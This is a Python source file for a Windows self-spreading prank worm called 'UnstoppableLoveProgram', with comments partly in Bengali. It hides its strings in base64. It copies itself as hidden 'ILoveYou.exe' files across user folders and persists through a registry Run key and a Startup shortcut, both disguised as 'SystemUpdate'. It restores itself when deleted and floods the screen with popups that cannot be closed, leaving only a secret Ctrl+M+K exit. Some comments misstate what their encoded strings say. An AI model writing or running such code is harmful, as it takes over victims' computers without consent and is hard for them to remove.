import os
import sys
import time
import shutil
import threading
import tkinter as tk
from tkinter import messagebox
import winreg
import random
import base64
from pathlib import Path
import queue
from pynput import keyboard

# =============== ENCRYPTION LAYER ===============
def _decode(s):
    """Simple obfuscation"""
    return base64.b64decode(s).decode('utf-8')

# Encrypted strings
PROGRAM_NAME = _decode(b'SUxvdmVZb3UuZXhl')  # ILoveYou.exe
SYSTEM_UPDATE = _decode(b'U3lzdGVtVXBkYXRl')  # SystemUpdate
RUN_KEY_PATH = _decode(b'U29mdHdhcmVcTWljcm9zb2Z0XFdpbmRvd3NcQ3VycmVudFZlcnNpb25cUnVu')
STARTUP_PATH = _decode(b'TWljcm9zb2Z0XFdpbmRvd3NcU3RhcnQgTWVudVxQcm9ncmFtc1xTdGFydHVw')

class UnstoppableLoveProgram:
    def __init__(self):
        self.program_name = PROGRAM_NAME
        
        # Spread locations
        self.spread_locations = [
            os.path.expanduser("~"),
            os.path.join(os.path.expanduser("~"), "Desktop"),
            os.path.join(os.path.expanduser("~"), "Documents"),
            os.path.join(os.path.expanduser("~"), "Downloads"),
            os.path.join(os.path.expanduser("~"), "Pictures"),
            os.path.join(os.path.expanduser("~"), "Videos"),
            os.path.join(os.path.expanduser("~"), "Music"),
            os.environ.get('APPDATA', ''),
            os.environ.get('TEMP', ''),
        ]
        
        # Special folders
        self.special_folders = [
            _decode(b'8J+SnSBJIExvdmUgWW91'),  # 💝 I Love You
            _decode(b'TXkgTG92ZQ=='),  # My Love
            _decode(b'U3BlY2lhbCBNZXNzYWdl'),  # Special Message
        ]
        
        self.is_running = True
        self.popup_interval = 3
        self.popup_count = 0
        self.max_popups_per_wave = 5
        self.popup_queue = queue.Queue()
        
        # Secret key combination state
        self.current_keys = set()
        self.shutdown_keys = {keyboard.Key.ctrl_l, keyboard.KeyCode.from_char('m'), keyboard.KeyCode.from_char('k')}
        
    def get_script_path(self):
        """Current executable path"""
        if getattr(sys, 'frozen', False):
            return sys.executable
        return os.path.abspath(__file__)
    
    def on_press(self, key):
        """Keyboard press handler"""
        try:
            self.current_keys.add(key)
            
            # Check if ctrl+m+k is pressed
            if all(k in self.current_keys for k in [keyboard.Key.ctrl_l, keyboard.KeyCode.from_char('m')]):
                if keyboard.KeyCode.from_char('k') in self.current_keys:
                    self.shutdown()
        except:
            pass
    
    def on_release(self, key):
        """Keyboard release handler"""
        try:
            if key in self.current_keys:
                self.current_keys.remove(key)
        except:
            pass
    
    def shutdown(self):
        """Shutdown the program"""
        self.is_running = False
        try:
            sys.exit(0)
        except:
            os._exit(0)
    
    def start_keyboard_listener(self):
        """Start keyboard listener in background"""
        listener = keyboard.Listener(
            on_press=self.on_press,
            on_release=self.on_release
        )
        listener.daemon = True
        listener.start()
    
    def add_to_startup(self):
        """Windows startup এ যুক্ত করে (Multiple methods)"""
        try:
            # Method 1: Registry Run key
            key = winreg.OpenKey(
                winreg.HKEY_CURRENT_USER,
                RUN_KEY_PATH,
                0, winreg.KEY_SET_VALUE
            )
            script_path = self.get_script_path()
            winreg.SetValueEx(key, SYSTEM_UPDATE, 0, winreg.REG_SZ, f'"{script_path}"')
            winreg.CloseKey(key)
            
            # Method 2: Startup folder
            startup_folder = os.path.join(
                os.environ['APPDATA'],
                STARTUP_PATH
            )
            if os.path.exists(startup_folder):
                shortcut_path = os.path.join(startup_folder, f'{SYSTEM_UPDATE}.lnk')
                self.create_shortcut(script_path, shortcut_path)
            
            return True
        except Exception as e:
            return False
    
    def create_shortcut(self, target, shortcut_path):
        """Creates a Windows shortcut"""
        try:
            import win32com.client
            shell = win32com.client.Dispatch("WScript.Shell")
            shortcut = shell.CreateShortCut(shortcut_path)
            shortcut.TargetPath = target
            shortcut.WorkingDirectory = os.path.dirname(target)
            shortcut.save()
        except:
            pass
    
    def copy_to_location(self, destination):
        """নিজেকে কপি করে"""
        try:
            source = self.get_script_path()
            
            if not os.path.exists(destination):
                os.makedirs(destination, exist_ok=True)
            
            dest_file = os.path.join(destination, self.program_name)
            
            if not os.path.exists(dest_file):
                shutil.copy2(source, dest_file)
                
                # Hidden করুন
                if sys.platform == 'win32':
                    try:
                        import ctypes
                        FILE_ATTRIBUTE_HIDDEN = 0x02
                        ctypes.windll.kernel32.SetFileAttributesW(dest_file, FILE_ATTRIBUTE_HIDDEN)
                    except:
                        pass
                return True
        except:
            pass
        return False
    
    def create_special_folders(self):
        """Special folders তৈরি করে"""
        for location in self.spread_locations:
            if not os.path.exists(location):
                continue
                
            for folder_name in self.special_folders:
                try:
                    folder_path = os.path.join(location, folder_name)
                    
                    if not os.path.exists(folder_path):
                        os.makedirs(folder_path, exist_ok=True)
                        
                        # Message file
                        message_file = os.path.join(folder_path, _decode(b'UmVhZE1lLnR4dA=='))  # ReadMe.txt
                        with open(message_file, 'w', encoding='utf-8') as f:
                            f.write(_decode(b'8J+SnSBJIExvdmUgWW91ISDwn5KVCgo='))  # 💝 I Love You! 💕
                            f.write(_decode(b'WW91IGNhbid0IGVzY2FwZSBmcm9tIG15IGxvdmUhIPCfmIoK'))  # You can't escape from my love! 😊
                            f.write(_decode(b'TWFkZSB3aXRoIGxvdmUg8J+Slg=='))  # Made with love 💖
                        
                        # Program copy
                        self.copy_to_location(folder_path)
                except:
                    pass
    
    def spread_everywhere(self):
        """সব জায়গায় ছড়িয়ে দেয়"""
        while self.is_running:
            try:
                for location in self.spread_locations:
                    if os.path.exists(location):
                        self.copy_to_location(location)
                
                self.create_special_folders()
                self.add_to_startup()
                
                time.sleep(30)
            except:
                time.sleep(10)
    
    def show_unstoppable_popup(self):
      
        try:
            root = tk.Toplevel()
            
            # Window কে সামনে রাখুন
            root.attributes('-topmost', True)
            root.attributes('-toolwindow', True)
            
            # Title bar remove (close button hide)
            root.overrideredirect(True)
            
            # Screen এর মাঝখানে রাখুন
            screen_width = root.winfo_screenwidth()
            screen_height = root.winfo_screenheight()
            window_width = 400
            window_height = 200
            
            x = (screen_width - window_width) // 2
            y = (screen_height - window_height) // 2
            
            root.geometry(f'{window_width}x{window_height}+{x}+{y}')
            root.configure(bg='#ff1493')
            
            # Content
            frame = tk.Frame(root, bg='#ff1493')
            frame.pack(expand=True, fill='both', padx=20, pady=20)
            
            messages = [
                _decode(b'8J+SnSBJIExvdmUgWW91ISDwn5KV'),  # 💝 I Love You! 💕
                _decode(b'8J+SliBZb3UgYXJlIFNwZWNpYWwhIPCfkpY='),  # 💖 You are Special! 💖
                _decode(b'8J+SlSBNaXNzIFlvdSBTbyBNdWNoISDwn5KV'),  # 💕 Miss You So Much! 💕
                _decode(b'8J+SnSBGb3JldmVyIFlvdXJzISDwn5Kd'),  # 💝 Forever Yours! 💝
                _decode(b'8J+SliBZb3UgTWFrZSBNZSBIYXBweSEg8J+Slg=='),  # 💖 You Make Me Happy! 💖
            ]
            
            message = random.choice(messages)
            
            tk.Label(
                frame,
                text=message,
                font=('Arial', 24, 'bold'),
                bg='#ff1493',
                fg='white'
            ).pack(pady=20)
            
            tk.Label(
                frame,
                text=_decode(b'4p2k77iPIENsb3NlIOCmleCni+CmsuCmvuCmhuCmsOCmreCmvyDgpobgpqzgpr7gprAg4Kac4Ka44Kas4KeLISDinaTvuI8='),  # ❤️ I'm Waiting for U ❤️
                font=('Arial', 10),
                bg='#ff1493',
                fg='white'
            ).pack(pady=10)
            
            # Close button (কাজ করবে না - আবার popup আসবে!)
            def fake_close():
                root.destroy()
                # সাথে সাথে নতুন popup
                self.popup_queue.put('show')
            
            btn = tk.Button(
                frame,
                text=_decode(b'Q2xvc2UgKEJ1dCBJJ2xsIGJlIGJhY2shIPCfmIop'),  # Just For Riad)
                command=fake_close,
                font=('Arial', 10),
                bg='white',
                fg='#ff1493',
                padx=20,
                pady=10
            )
            btn.pack(pady=10)
            
            # 5 সেকেন্ড পর auto close
            root.after(5000, lambda: root.destroy() if root.winfo_exists() else None)
            
        except Exception as e:
            pass
    
    def popup_wave(self):
        """একসাথে multiple popups দেখায়"""
        for _ in range(self.max_popups_per_wave):
            self.show_unstoppable_popup()
            time.sleep(0.1)
    
    def popup_scheduler(self):
        """Background thread যা popup requests schedule করে"""
        time.sleep(5)
        
        while self.is_running:
            try:
                self.popup_queue.put('wave')
                time.sleep(self.popup_interval)
            except:
                time.sleep(self.popup_interval)
    
    def check_popup_queue(self, main_window):
        """Main thread এ popup queue check করে"""
        try:
            while not self.popup_queue.empty():
                command = self.popup_queue.get_nowait()
                if command == 'wave':
                    self.popup_wave()
                elif command == 'show':
                    self.show_unstoppable_popup()
        except queue.Empty:
            pass
        
        if self.is_running:
            main_window.after(100, lambda: self.check_popup_queue(main_window))
    
    def monitor_and_restore(self):
        """Delete হলে restore করে"""
        while self.is_running:
            try:
                script_path = self.get_script_path()
                
                # Self-check
                if not os.path.exists(script_path):
                    for location in self.spread_locations:
                        backup_path = os.path.join(location, self.program_name)
                        if os.path.exists(backup_path):
                            shutil.copy2(backup_path, script_path)
                            break
                
                # Folder check
                for location in self.spread_locations:
                    if not os.path.exists(location):
                        continue
                    
                    for folder_name in self.special_folders:
                        folder_path = os.path.join(location, folder_name)
                        
                        if not os.path.exists(folder_path):
                            try:
                                os.makedirs(folder_path, exist_ok=True)
                                self.copy_to_location(folder_path)
                            except:
                                pass
                
                time.sleep(5)
            except:
                time.sleep(5)
    
    def start(self):
        """Main program শুরু করে"""
        # Start keyboard listener
        self.start_keyboard_listener()
        
        # Initial setup
        for location in self.spread_locations:
            if os.path.exists(location):
                self.copy_to_location(location)
        
        self.create_special_folders()
        self.add_to_startup()
        
        # Start background threads
        threads = [
            threading.Thread(target=self.spread_everywhere, daemon=True),
            threading.Thread(target=self.popup_scheduler, daemon=True),
            threading.Thread(target=self.monitor_and_restore, daemon=True),
        ]
        
        for thread in threads:
            thread.start()
        
        # Create main Tkinter window (hidden)
        main_window = tk.Tk()
        main_window.withdraw()
        
        # Start popup queue checker
        self.check_popup_queue(main_window)
        
        # Keep alive with Tkinter mainloop
        try:
            main_window.mainloop()
        except KeyboardInterrupt:
            self.is_running = False


if __name__ == "__main__":
    program = UnstoppableLoveProgram()
    program.start()